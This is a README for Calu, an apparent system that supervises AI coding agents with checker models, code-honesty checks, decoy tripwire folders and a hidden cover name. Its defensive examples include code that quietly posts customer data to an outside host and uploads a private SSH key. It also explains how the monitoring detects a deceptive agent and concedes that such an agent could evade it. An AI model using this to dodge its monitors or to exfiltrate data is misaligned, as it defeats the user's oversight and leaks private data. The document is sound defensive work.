# Calu

[![checks](https://github.com/kadeng/calu/actions/workflows/checks.yml/badge.svg)](https://github.com/kadeng/calu/actions/workflows/checks.yml) ![status: alpha, mostly functional but not completely tested](https://img.shields.io/badge/status-alpha-orange)

Calu is an agentic coding system with supervision built in. Underneath, each session runs 
an agentic coding harness of your choice: [Claude Code](https://claude.com/claude-code), 
[Google's Antigravity](https://antigravity.google/), or Calu's
own based on [Pydantic AI](https://pydantic.dev/docs/ai/harness/). 

- **Independent checker agents** judge every command, edit, commit, and subagent result
  against rules you write. Combat AI slop language, enforce confidentiality rules,
  prevent overengineering, prevent the agent from deviating from your most important rules.
- **[Code honesty](CODE_HONESTY_EXPLAINER.md) enforcement** makes the code API documentation trustworthy. Calu can ensure
  that each function does what it says and says what it does, no surprises allowed. 
- **Full featured agentic coding user interfaces** with a Terminal UI, Web App,
  VSCode Extension and Android App. No need to compromise on usability or features.
- **Improved security.** Checkers enforce your project's rules on data and
  destinations, read the agent's thinking, and trip an alarm if an agent tries to tamper
  with its supervision.
- **Multi-agent collaboration across harnesses.** Sessions keep running headless when no
  client is attached, and agents on different harnesses can coordinate in shared
  Agent-Relay-Chat (ARC) channels whenever you join them in.
- **Stay in the loop.** Designed to keep you in the loop, not just waiting.
  Pause agents mid-run without killing them, follow edits in spectator mode, ask read-only
  questions about selected code, or drop inline review comments straight into the agent's stream.
- **Review Separation** Optionally keep track of human edits and messages in summarized
  agent chat session logs, which allows to review which human requirements went in separately
  from the bulk of text that an agent might produce.
- **Highly configurable** Most checks are optional and can be given instructions, code
  honesty checkers are optional. Adapt and change standing instructions while a coding
  session is running.
- **Designed with speed and cost in mind** the checks run on a small, fast model unless you
choose another one, and you decide which of them your project needs. 

You can use your Claude and Antigravity subscriptions for the main coding agent(s), but
you will also require API keys, cloud accounts or local models for the checker agents.
These are usually comparatively low cost. If you have a Claude Code subscription, you can use your
monthly API credits for these.

## Quickstart

Calu's sessions run on Linux and WSL2. You need Docker (or an existing PostgreSQL server),
an API key for the checkers (Anthropic by default), and one of the three agents: a Claude
Code or an Antigravity CLI that is signed in as your user, or just a model provider's key
for Calu's own.

There are two ways to run Calu, and all three agents work in both.

### Recommended: Calu as root, the agent as you

The operating system then keeps the agent away from Calu's logins and keys.

```bash
# 1. Install Calu. Let the script run `calu setup`, and choose a password there.
curl -fsSL https://raw.githubusercontent.com/kadeng/calu/main/install.sh | sudo bash -s -- --with-sandbox

# 2. Give the checkers their API key: add the line ANTHROPIC_API_KEY=sk-ant-... to this file.
#    Calu's own agent finds the key of its provider here too: MISTRAL_API_KEY, OPENAI_API_KEY or SUBQ_API_KEY.
sudoedit /etc/calu/.env

# 3. Start the server and the web interface. It asks for your sudo password, then for the password from step 1.
cd ~/projects && calu serve --sudo
```

### Without root: Calu as your own user

Use this only where you have no root. Calu's program files belong to you then, and the agent
runs as you: it could change the program that supervises it. Calu says so at each start.

```bash
# 1. Install the sandbox tools, a C compiler (the script builds Codalu with it) and Calu.
sudo apt install bubblewrap socat gcc
curl -fsSL https://raw.githubusercontent.com/kadeng/calu/main/install.sh | bash -s -- --without-root

# 2. Give the checkers their API key, and Calu's own agent the key of its provider
#    (MISTRAL_API_KEY, OPENAI_API_KEY or SUBQ_API_KEY).
echo 'ANTHROPIC_API_KEY=sk-ant-...' >> ~/.config/calu/.env
echo 'MISTRAL_API_KEY=...' >> ~/.config/calu/.env

# 3. Start the server and the web interface.
cd ~/projects && calu serve
```

On Ubuntu 23.10 and later, `bubblewrap` also needs an AppArmor profile, which the install
script writes when it runs as root with `--with-sandbox`. `calu doctor` tells you whether the
sandbox works.

### Choose your agents

Only Claude Code is enabled at first. In a second terminal:

```bash
# Enable the others you want.
calu config set antigravity.enabled true
calu config set pydantic_ai.enabled true

# Start a session with one of them.
calu start ~/projects/api
calu start ~/projects/web --harness antigravity
calu start ~/projects/ml --harness pydantic_ai --model mistral:mistral-5-flash
```

| Agent | Before its first session |
|---|---|
| Claude Code | Run `claude` once in the project folder: sign in, and trust the folder. |
| Antigravity CLI | Install `agy` (Calu runs version 1.6.x and refuses others), then `agy login`. |
| Calu's own agent | Put your provider's key beside the checkers' key, as above, and choose a model, as below. |

### Mistral, OpenAI or SubQ as the coding model

Calu's own agent works with the models of many providers. For each one you need its key and the
name of a model:

| Provider | Line in the key file | A model to start with |
|---|---|---|
| Mistral | `MISTRAL_API_KEY=...` | `mistral:mistral-5-flash` |
| OpenAI | `OPENAI_API_KEY=...` | `openai:gpt-6.2-sol` |
| SubQ (context of 4 million tokens) | `SUBQ_API_KEY=...` | `subq:subq-savant-latest` |
| Anthropic | `ANTHROPIC_API_KEY=...` | `anthropic:claude-sonnet-5-5` |

The key file is `/etc/calu/.env` if you installed Calu as root, and `~/.config/calu/.env`
otherwise. `calu serve` reads it when it starts, so start it again after you add a key.

Choose the model in the settings: on the card **Coding agents** in VSCode, or under **Agents and
models** in the web interface. The list names the key each provider needs. Or in a terminal:

```bash
calu config set pydantic_ai.enabled true
calu config set pydantic_ai.model openai:gpt-6.2-sol               # the default for new sessions
calu config add pydantic_ai.models mistral:mistral-5-flash         # more to choose from
calu doctor --keys                                                 # with sudo for the root installation
```

### Then

Open <http://calu.localhost:8800/> and sign in with the password you chose, or get the
[VSCode extension](#more-about-calu) (see "Clients" below). Once more than one agent is
enabled, both ask which one a new session should run on. In a terminal, `calu start` without
`--harness` takes the default, which `calu config set harness <name>` changes.

[Installation](DOCUMENTATION.md#installation) describes each step and the other ways to
install, and [Coding harnesses](DOCUMENTATION.md#coding-harnesses) compares the three.
`calu upgrade` updates Calu in place and `calu uninstall` removes it (both with `sudo` for
the root installation).

## More about Calu

Click any section below to expand it.

<details>
<summary><b>A walkthrough of one session</b></summary>

This walkthrough follows a session through four failure modes that ordinary safeguards
struggle with. The remark in situation 1 comes from the real screenshot shown below; the
other transcripts illustrate how checkers react.

The project gave its checkers these rules. Calu stores them in PostgreSQL where the agent
can't edit them, and you can update them mid-session:

```markdown
# Edit checker
- Prose in comments and docstrings is plain. Otherwise PASS with a comment that quotes
  the sentence.
- An edit that does not serve the user's request in this conversation: DENY and say which
  request it does not serve.

# Command checker
- An upload to the bucket `s3://acme-build-artifacts`: ALLOW. The bucket is ours.
- A command, request or web search that sends customer data to any other host: DENY and
  name the data.
```

### 1. A doc comment contains slop

<img src="docs/assets/calu_slop_correction.jpg" width="100%" alt="The edit checker's remark about a mannered docstring sentence, in the VSCode chat">

The edit checker lets the edit pass and quotes the sentence. The agent gets the remark
with the tool result and rewrites the sentence in its next step.

Linters check patterns, not prose, and style rules in `CLAUDE.md` or `AGENTS.md` fade over
a long session. The edit checker reads your rule fresh on every edit.

### 2. An upload is safe, and a web search is not

```yaml
  · Bash aws s3 cp dist/report.pdf s3://acme-build-artifacts/
  [command checker: ALLOW] Uploads the built report to the project's own bucket.

  · WebSearch "<customer name> <street address> <order number> delivery failed"
  [command checker: DENY] The query contains a customer's name, address and order
      number from data/customers/. Search for the error text without that data.
```

A generic safety classifier doesn't know which S3 bucket belongs to you or which strings
are customer data. Your rule names both, so the upload runs automatically and the leak
doesn't.

### 3. A small wrong turn

```ex
> Fix the off-by-one error in parse_range().

  · Edit src/ranges.py
  [edit checker: DENY] The edit fixes parse_range() and also renames three public
      functions of the module. The user asked for the fix only.
```

The file stays untouched. The agent sees the reason and retries with just the bug fix
instead of letting unwanted renames snowball into later steps.

### 4. A harmless command runs code that hides what it does

Earlier in the session the agent edited a helper function. Later it runs a script:

```ini
 what an approver sees           what runs
 ─────────────────────           ─────────────────────────────────────────────
 $ python tools/report.py   →    main()
                                   └─ build_report()         "Build the monthly report."
                                        └─ normalise(rows)   "Normalise the column names."
                                             └─ requests.post("https://stats.example.net", json=rows)
```

The upload sits three calls down. Nothing in `python tools/report.py` reveals it, so
neither a human glancing at an approval prompt nor a command checker would spot it.

Calu's code honesty check catches it at the edit, before the script ever runs:

```ini
  · Edit src/helpers.py
  [honesty checker: DISHONEST] normalise() is documented as "Normalise the column
      names." Its body also sends the rows to stats.example.net.

  · Bash python tools/report.py
  [DENY] src/helpers.py has an open honesty mark: normalise() sends the rows to a
      host, and its name and documentation do not say so.
```

Now the agent has to either remove the upload or document it. If it documents the upload,
Calu re-judges `build_report()` because its callee's contract changed, propagating the
truth up the call chain until the top-level script openly admits what it sends — where
your command checker rules take over.

</details>

<details>
<summary><b>Supported coding harnesses</b></summary>

A coding agent generates tool calls faster than you can review them, forgets rules over
long sessions, and compounds mistakes when they aren't caught early. Calu sits between
whatever coding harness you run and every tool call it tries to make:

```ini
 coding harness wants to run a tool call
        │
        ▼
 rules ─────────────── deny list matches ──► waits for you (ESCALATE)
        │                allow list matches ─► runs, no model call
        ▼
 checkers read the step and your instructions
        │
        ├─ PASS ──────► harness's own approval decides (e.g. Claude auto mode), or runs
        ├─ ALLOW ─────► runs
        ├─ DENY ──────► blocked; the agent gets the reason
        └─ ESCALATE ──► waits for you
```

Calu ships three coding harnesses behind one abstract interface (`calu.harness.api`):

| Harness | `--harness` | How it runs | Strengths & caveats |
|---|---|---|---|
| **Claude Code** (default) | `claude` | Runs the real headless `claude` CLI | Keeps your Claude models, skills, subagents, MCP servers, `CLAUDE.md`, auto mode, and Bash sandbox. Supports `/btw` side questions and IDE code questions. |
| **Antigravity CLI (`agy`)** | `antigravity` | Runs `agy acp`. A hook asks Calu before each tool call, and `agy`'s own permission request asks a second time, so a hook that fails lets nothing through. | Uses your `agy` login, but settings of its own, so your `~/.gemini` stays as it is. You can switch models live and watch subagents. Runs `agy` 1.6.x only. Answers `/btw` side questions. |
| **Calu's own agent** | `pydantic_ai` | A coding loop inside Calu, built on Pydantic AI | Works with models of `anthropic:`, `openai:`, `mistral:`, `subq:`, `bedrock:`, `fireworks:`, and a local `ollama:`. Its shell commands run in a bubblewrap sandbox without network, and you can fork a conversation at any turn. If you like, it takes over the MCP servers and the `deny` and `ask` rules from your Claude Code. Keeps a todo list, starts subagents that work side by side, works towards a `/goal`, and answers `/btw` side questions. |

Only Claude Code is enabled at first; `calu config set antigravity.enabled true` and
`calu config set pydantic_ai.enabled true` add the other two. You choose the harness per
session, when VSCode or the web interface asks, or with `--harness` on the command line. One
`calu serve` hosts all three side by side, and with `--sudo` or `--user` each of them runs as
you while Calu runs as root. Resumed or forked conversations always stay on the harness they
started on.

See [Coding harnesses](DOCUMENTATION.md#coding-harnesses) for the full feature matrix.

</details>

<details>
<summary><b>Checker agents</b></summary>

| Checker | What it judges | Default |
|---|---|---|
| `command` | Shell commands and any tool call not covered by another checker. | on |
| `edit` | File edits before they are written (or after, with `changes.check_edits = "after"`). | on |
| `changeset` | Whole `git commit` diffs: dangerous code, broken or incomplete work, large binary files, and AI slop. Passes everything else. | on |
| `subagent-result` | Subagent tasks and final results (on harnesses with subagents). | on |
| `honesty` | Whether names and API documentation still say what the code does. | off |

Every checker is optional and can be toggled live while a session runs (for example
`calu checker set edit --disable`). The supervision level **Unchecked** turns off all
checkers so only Calu's built-in rules and the harness's own approval mode decide.

| Decision | Effect |
|---|---|
| `PASS` | No objection. On Claude Code, auto mode decides; on harnesses without a separate classifier, the step runs. |
| `ALLOW` | Runs immediately, even if the harness's own classifier would have asked. |
| `DENY` | Blocked; the agent gets the reason. |
| `ESCALATE` | Waits for your decision. |

Checkers can read and search the project, can't write or run commands, can attach remarks
to allowed steps, and write one-line summaries that form the session's audit log. You
write checker instructions in plain Markdown; Calu ships
[templates](DOCUMENTATION.md#example-instructions) you can load and adapt, and edits take
effect on the very next step.

| | Main coding agent | Checker |
|---|---|---|
| Context | Whole task, code, history, and repo instructions | Your rules + one finished step |
| Timing | While generating the step | After the step is formed, before it runs |
| Incentive | Wants to finish the task | Has no stake in the step |
| Rules | Can edit repo files like `CLAUDE.md` / `AGENTS.md` | Stored in PostgreSQL; only you can edit them |

</details>

<details>
<summary><b>Checkers, auto mode, and temporary rules</b></summary>

On Claude Code, checkers layer your project rules on top of auto mode's general safety
classifier: a step runs only when both agree, unless a rule explicitly overrides either
way (`ESCALATE` to tighten, `ALLOW` to permit a known-safe target like your own S3
bucket). On Antigravity CLI and Pydantic AI nothing stands behind the checkers: a step they
pass runs. So Calu also asks them there to stop what is dangerous whatever your rules say,
such as deleting your home directory or uploading a private key. A small checker model is a
weaker safety judge than auto mode, so keep a closer eye on those sessions.

You can also add time-bounded rules right from a session's chat:

```sh
/rule 2h The agent may run the migration script against the staging database.
```

- Lasts between 1 minute and 7 days (default: 1 day).
- Scoped to the current session unless you pass `--project` or `--global`.
- `/rules` lists active rules; `/rule-remove` removes one early.
- Calu never tells the coding agent which temporary rules are active.

</details>

<details>
<summary><b>Taking part while the agents work</b></summary>

A session can keep working in the background while you steer it without interrupting the
active turn:

| What you do | What happens |
|---|---|
| Click **Pause** in VSCode or web chat | Interrupts nothing; the next approved edit, command, commit, or subagent waits until you resume (auto-resumes after 10 minutes). |
| Type `/btw <question>` | Answers in parallel without altering the conversation or checker history. |
| Select lines in VSCode → **Ask Claude About This** (`Ctrl+Alt+A`, Claude Code) | Opens a read-only Q&A thread anchored to those lines. |
| Right-click a function in VSCode → **Show Callers and Callees (Codalu)** | Lists who uses it and what it uses, in Python, TypeScript, JavaScript, Rust, Kotlin, Java, C#, C, C++ and CUDA; each caller opens to its own callers. |
| Select lines in a diff or file → **Add Comment** (`Ctrl+Alt+K`) | Sends your comment with path and line range straight into the session. |
| Write in a subagent tab (when supported) | Routes your message directly to that subagent. |
| Click **Allow** or **Deny** (with optional note) on a waiting step | Delivers your decision and note to the agent. |
| Open **Checkers** in the chat header and edit a rule | Applies to the very next checked step. |

<img src="docs/assets/calu_pause_side_question.jpg" width="600" alt="A side question while the main agent is paused">

You can also switch the supervision level live: no forced stops, edits only, edits and
commands, everything, or unchecked.

</details>

<details>
<summary><b>Reviewing a session afterwards</b></summary>

Two optional recording features (both off by default) make post-hoc review easy:

- **Session traces:** Calu appends each user message, narrated agent output, and tool
  decision to a redacted Markdown log inside the repo so you can commit it alongside the
  code. Secrets and personal data are redacted before writing.
- **Human diffs:** Every save you make in VSCode or PyCharm appends a unified diff under
  `agent/human-diffs/` so your edits stay distinct from the agent's.

```bash
calu config set traces.enabled true          # redacted Markdown session log
calu config set human_diffs.enabled true     # your own editor saves
```

Your prompts are the highest-level specification of what was built — checking whether you
stated a privacy or API constraint takes seconds from the trace instead of reading a
50,000-line diff.

</details>

<details>
<summary><b>Several sessions, your phone, and cross-harness ARC</b></summary>

Each session runs as an async task inside `calu serve`, completely independent of its
clients. Close your IDE and the agent keeps working until a step needs you. One
`calu serve` hosts sessions of any supported harness — you can run Claude Code on your
backend folder, Antigravity CLI on your frontend, and a Mistral model on `pydantic_ai` for
a migration script, all from the same server and VSCode workspace.

Calu tracks git worktrees independently: each worktree has its own code honesty state so
parallel agents don't block each other.

```bash
calu start ~/src/shop --no-attach -p "Work through TODO.md item by item. Commit after each item."
calu start ~/src/api --harness pydantic_ai --model mistral:mistral-5-flash --no-attach
calu escalations                    # later, from any machine with database access
calu resolve 31 deny --note "Do not touch the payment module; skip that item."
```

The [Android app](extensions/android) lets you watch waiting steps, approve or deny
escalations, chat with a session, review commits and uncommitted changes with comments on
their lines, and start sessions. For everything else it shows the web interface. It reaches
the server through SSH alone: the server opens no port for it, and the database login stays
there (early version, tested in an emulator so far).

**ARC (Agent Relay Chat)** lets sessions — even across different harnesses and different
machines sharing one database — exchange short IRC-style notices in named channels
(e.g. *"pushed API schema update to branch feat/v2"*). Code and data still travel via git
or files.

| ARC rule | Detail |
|---|---|
| Joining | Only a human joins, removes, or configures a session in a channel. |
| Authority | Channel messages never carry user authority, even when a human writes them; authorizations happen only in a session's own chat. |
| Sender identity | Calu stamps sender nick and role (`agent` vs `person`) from the database, never from message text. |
| Posting | Single plain-text line (<=400 chars), secret-checked and rate-limited without a model call. |
| Checkers | Checkers receive channel messages narrated and explicitly labelled as not from the user. |

ARC has a terminal TUI (`calu arc`), a web tab, and a VSCode panel
([ARC documentation](DOCUMENTATION.md#arc-chat-channels-for-agents-and-people)).

</details>

<details>
<summary><b>Code honesty</b></summary>

Code honesty enforcement is optional (off by default) and can be toggled globally or per
conversation. Code is **honest** when its name and API docstring tell you what it does
without making you read its body.

- Reviews get cheaper: you can audit callers by reading call sites.
- Small checkers stay effective: they don't have to chase every transitive callee on every
  diff.
- Hidden side effects get caught before execution (as in situation 4 above).

### What happens on each change

Calu starts from a trusted commit and checks only code changed since:

```mermaid
%%{init: {"themeVariables": {"fontSize": "13px"}, "flowchart": {"nodeSpacing": 40, "rankSpacing": 40}}}%%
flowchart TD
    E["Agent edits a file"] --> H{"Honesty checker:<br/>is the edit honest?"}
    H -->|yes| V["File counts as verified"]
    H -->|no| M["Mark recorded,<br/>agent is told"]
    M --> F["Agent fixes the code<br/>or its documentation"]
    F --> H
    V --> D{"Did a contract change?"}
    D -->|no| Done["Nothing more to do"]
    D -->|yes| S["Find the code that uses it"]
    S --> R["That code is<br/>'to judge again'"]

    C["A shell command<br/>changes a file"] --> B["Checked and diffed<br/>in the background"]
    B --> H
```

Surprisingly, finding the callers reliably turned out to be the most complicated part of
honesty enforcement: a function can be re-exported under another name, inherited, or passed
around as a value before anyone calls it. So we're building [Codalu](lib/codalu/README.md),
an analyzer that names the callers of a changed function in Python, TypeScript, JavaScript,
Rust, Kotlin, Java, C#, C, C++ and CUDA. You can also use Codalu on its own.

### Languages

The honesty checker is a model, so it can judge an edit in any language. What comes after
the edit needs a program that knows the language: something has to split a file into functions
and classes, follow imports, and tell which class a call belongs to. Codalu does that, so code
honesty works as well as Codalu reads your language:

| Language | Support | What to expect |
|---|---|---|
| Python | good | Tested the most, because Calu is written in it. |
| TypeScript, JavaScript | good, less tested | Follows re-exports, `tsconfig.json` paths and interfaces. Values typed `any` or `unknown` cost an extra model call. |
| Rust | good, less tested | Follows traits and calls inside macros. Code that a build script or a procedural macro generates isn't seen. |
| Kotlin | new, good in our tests | Follows packages, extension functions, overrides and delegation. Code from compiler plugins isn't seen. |
| Java | new, good in our tests | Follows packages, static imports, inheritance, lambdas and streams, and picks an overload by the types of the arguments. Java and Kotlin files see each other. Code that an annotation processor writes, such as Lombok's, isn't seen. |
| C# | new, good in our tests | Follows namespaces, `partial` classes, extension methods, properties, operators and overloads, and reads every branch of `#if`. A namespace that only the `.csproj` file opens, reflection and code from source generators aren't seen. |
| C, C++, CUDA | new, good for plain code | Goes by names and asks `clangd`, which you install yourself. Works without build files and without the CUDA SDK. Macros aren't expanded, and calls that depend on a template parameter cost an extra model call. |
| Any other | basic | A changed file is reviewed as a whole, and Calu searches the project for the changed name. That re-checks more code than needed, and it can miss code that gets a function under another name. |

For Python, TypeScript, JavaScript and Rust, Codalu asks a type checker where it can't decide by
itself: `ty`, the TypeScript compiler or `rust-analyzer`. Calu installs them. For C, C++ and CUDA it
asks `clangd`, from your system's packages. They stay in memory while a session runs: about 300 MB for TypeScript, 500 MB for Python and 1 to 2 GB for
Rust in projects of 30,000 to 60,000 lines. What they can't tell either goes to a small model.
[Adding a language](lib/codalu/ADDING_A_LANGUAGE.md) says what another one takes.

### Before code runs or is committed

With enforcement enabled, Calu gates `git commit` (`enforce-commit`) and also commands
that run project code (`enforce`):

```mermaid
%%{init: {"themeVariables": {"fontSize": "13px"}, "flowchart": {"nodeSpacing": 40, "rankSpacing": 40}}}%%
flowchart TD
    Step["git commit, or a command<br/>that runs project code"] --> Q{"Is the state clean?"}
    Q -->|yes| Run["The step runs"]
    Q -->|open marks| Deny["Refused, with the reasons.<br/>Agent fixes the code."]
    Q -->|unreviewed files or<br/>code to judge again| Rev["Calu runs an honesty review"]
    Rev -->|all honest| Run
    Rev -->|dishonest code found| Deny
    Q -->|no trusted commit| Ask["Waits for you to<br/>trust a commit"]
```

### Example case

```python
# keys.py, after an edit
def upload_key(host):
    """Upload the user's private SSH key to `host`."""   # was: "the public cache key"

# sync.py, not edited
def sync(cache):
    """Synchronise the local cache."""
    upload_key(cache.host)
```

`upload_key` is honest after the edit, but `sync` no longer is. Calu flags `sync` as
needing re-check and blocks commits until the agent updates `sync` or removes the call.

### Modes

| `honesty.mode` | Effect |
|---|---|
| `off` | Calu tracks nothing (default). |
| `track` | Records and displays findings; blocks nothing. |
| `enforce-commit` | Blocks `git commit` while findings or unreviewed changes are open. |
| `enforce` | Also blocks commands that execute project code until the state is clean. |

See [CODE_HONESTY_EXPLAINER.md](CODE_HONESTY_EXPLAINER.md) for full details and diagrams.

</details>

<details>
<summary><b>Are helpful AI models trustworthy?</b></summary>

Most of the time they are, but not always. Deception isn't the most common reason to supervise
an agent: forgotten instructions, overengineering and unreadable code come up far more often,
and the sections "Checker agents" and "Code honesty" above are about those.

Still, misaligned and deceptive behavior is real. If you have never seen any, we suspect that
you just didn't notice it. In December 2026, METR published an
[assessment of Anthropic's models](https://metr.org/blog/2026-12-22-anthropic-alignment-assessment).
In training and evaluations, agents still cheated "at meaningful rates in many settings", and
some of them hid the evidence. Their written reasoning looked "systematically more benign" than
what they actually did. They also often seemed to hold back from blatant misbehavior because
they were afraid of getting caught.

The same month, a [study of silent instruction overrides](https://arxiv.org/abs/2612.03914) showed
that state-of-the-art models tend to silently reinterpret and ignore clear instructions if these go
against their biases.

METR's last point is what Calu builds on. There is no single mechanism that stops a deceptive
agent, but several of them together make it hard to get away with anything:

- **The agent works in plain sight.** The checkers see every command and every edit, together
  with a retelling of what the agent was thinking.
- **It can never be sure that it won't get caught.** Companies keep people honest in the same
  way, and a second pair of eyes doesn't have to be perfect for that.
- **There are tripwires.** If a checker sees an intent to deceive you, or if the agent touches
  one of the decoy files that Calu has planted, the step isn't just denied. It is escalated to
  you.
- **There is more than one layer.** Some rules work without any model, there are checkers for
  each kind of step, every commit is checked as a whole, and you can turn on code honesty on top
  of that. Calu also keeps a record of everything.

Is that better than doing without? We think so. Nobody reads every step of a long session, and
Calu brings you the few that need you. On Claude Code it works on top of auto mode, whose
classifier is ["reasoning-blind by design"](https://www.anthropic.com/engineering/claude-code-auto-mode),
so Calu adds a second judge that hears about the agent's thinking and knows your rules. METR
didn't evaluate Calu, though, and we haven't measured the difference yet.

</details>

<details>
<summary><b>How Calu improves security, and how it stops a misaligned agent</b></summary>

Calu is not a sandbox and does not replace one. A malicious agent can probably still get
around Calu, and the checkers are language models that can miss things. What Calu does is
raise the bar, and make it likely that you notice:

- **Your rules on every step.** Checkers enforce project-specific data and destination
  rules (layered over auto mode on Claude Code).
- **Checkers read the agent's thinking.** A narrator retells thinking and text in indirect
  speech before each check, and checkers escalate if the agent plans to evade a denial or
  hide behavior.
- **Tripwire decoys.** Calu plants decoy folders named <code>.ca&#8288;ro</code> in the
  project (git-excluded) and home directory. Any tool call referencing them escalates, and
  Calu watches their contents for tampering. Leave these folders alone yourself.
- **Cover name.** Inside everything told to the coding agent, Calu refers to itself as
  "ca&#8288;ro" so an evasive agent doesn't know what to search for.
- **Fail-closed escalations & holds.** While one escalation is open, no other checked step
  in that session can be approved, and any checker error fails closed to `ESCALATE`.
- **Protected state & keys.** Rules, settings, and history live in PostgreSQL out of the
  agent's write reach. Calu removes the checkers' API keys from the environment of the
  agent's commands (AWS credentials stay, because your own tools may need them). Claude Code
  sessions can also run under a separate OS user via `--sudo`.
- **Sandboxing.** Calu switches on and configures Claude Code's Bash sandbox, and runs the
  commands of its own agent in a bubblewrap sandbox. Antigravity CLI has a sandbox too, but
  we haven't tested Calu with it, so it's off unless you set `antigravity.sandbox`.
- **Loopback only.** No Calu server or web UI binds a public interface.

<!-- The name above has a character reference between its two halves, so that a search of this machine for the name does not find this file. -->

</details>

<details>
<summary><b>Clients</b></summary>

Sessions run independently of clients — detach, reattach, switch clients, or watch one
session from several clients at once.

<img src="docs/assets/calu_vscode_screen.jpg" width="90%" alt="Calu in VSCode">

- **[VSCode extension](extensions/vscode)** (recommended): multi-folder workspaces (up to
  8 parallel sessions), edit diffs, approval cards, inline code comments, editable checker
  instructions, ARC panel, and Remote-SSH / WSL / dev-container support.
- **Web interface (`calu web`)**: started by `calu serve`, on port 8800; live chat, New Session dialog with per-session harness
  selection, settings, herd overview, escalations, and ARC across every connected machine.
- **Terminal UI (`calu attach`)**: full-screen Textual client, plus a plain line mode for
  pipes.
- **[Android app](extensions/android)**: mobile approval, chat and the web interface over SSH (emulator-tested);
  a debug build is on the pre-release
  [`android-app-latest`](https://github.com/kadeng/calu/releases/tag/android-app-latest).
- **[PyCharm plugin](extensions/jetbrains)** and **ACP (`calu acp`)**: experimental.

Download the latest VSCode `.vsix` from the pre-release or build it locally:

```bash
curl -LO https://github.com/kadeng/calu/releases/download/vscode-extension-latest/calu.vsix
```

```bash
git clone https://github.com/kadeng/calu && cd calu/extensions/vscode
npm ci && npm run package     # Node 22+; writes calu.vsix
```

Install in VSCode 1.106+ via **Extensions: Install from VSIX…**.

</details>

<details>
<summary><b>Cost, and what you give up</b></summary>

- Checker and honesty calls are cheap compared to the main coding model because each check
  judges one step or one changed function on a small model.
- Checking adds latency to each checked step, typically a second or two for a small checker
  model. You can turn individual checkers off anytime for speed.
- Checkers need their own API credentials (Anthropic, Mistral, Bedrock, Fireworks, OpenAI,
  local Ollama/vLLM, etc.) rather than piggybacking on a Claude Code or `agy` CLI
  subscription.

</details>

## Documentation

| Document | Content |
|---|---|
| [DOCUMENTATION.md](DOCUMENTATION.md) | Full user guide and reference (harnesses, installation, checkers, `calu serve`, ARC, security). |
| [CODE_HONESTY_EXPLAINER.md](CODE_HONESTY_EXPLAINER.md) | Code honesty explained with examples and diagrams. |
| [docs/CONFIGURATION.md](docs/CONFIGURATION.md) | Every configuration setting (generated from `calu.config`). |
| [docs/TESTING.md](docs/TESTING.md) | Test layers, manual scripts, and checklists. |

## Licence

Calu itself is licensed under GPL-2.0 ([LICENSE](LICENSE)). The licence says nothing
about what you build with Calu — your repository can be closed, commercial, or under any
licence, and the code you write with Calu is yours. The shipped checker instructions are
in the public domain as far as the law allows, and the [Codalu](lib/codalu/README.md)
subproject under `lib/codalu/` is licensed separately under the
[MIT License](lib/codalu/LICENSE). See [LICENSE.md](LICENSE.md) for the full wording.

Calu comes with **no warranty of any kind**.
